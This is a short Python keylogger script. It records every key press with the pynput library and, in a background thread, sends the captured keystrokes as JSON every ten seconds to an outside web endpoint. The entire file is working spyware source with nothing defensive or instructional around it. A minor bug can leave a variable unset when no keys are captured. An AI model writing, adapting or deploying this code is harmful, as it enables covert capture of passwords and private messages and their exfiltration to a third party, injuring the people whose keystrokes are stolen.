from pynput.keyboard import Key, Listener
import threading
import time
import http.client
import json

keystrokes = []
lock = threading.Lock()

# Function to send data using http.client
def send_data_httpclient(data):
    try:
        conn = http.client.HTTPSConnection('eoizw6bu97fcimg.m.pipedream.net')
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"keystrokes": data})
        conn.request("POST", "/", payload, headers)
        response = conn.getresponse()
        print("Sent:", response.status, response.reason)
        # print(response.read().decode())
        conn.close()
    except Exception as e:
        print("Failed to send:", e)

# Background thread: sends data every 10s
def send_data_periodically():
    while True:
        time.sleep(10)
        with lock:
            if keystrokes:
                data_copy = keystrokes.copy()
                keystrokes.clear()
        if data_copy:
            send_data_httpclient(data_copy)

# Called on key press
def on_press(key):
    with lock:
        try:
            keystrokes.append(key.char)
        except AttributeError:
            keystrokes.append(str(key))

# Start sender thread
sender_thread = threading.Thread(target=send_data_periodically, daemon=True)
sender_thread.start()

# Start listening to keyboard
with Listener(on_press=on_press) as listener:
    listener.join()
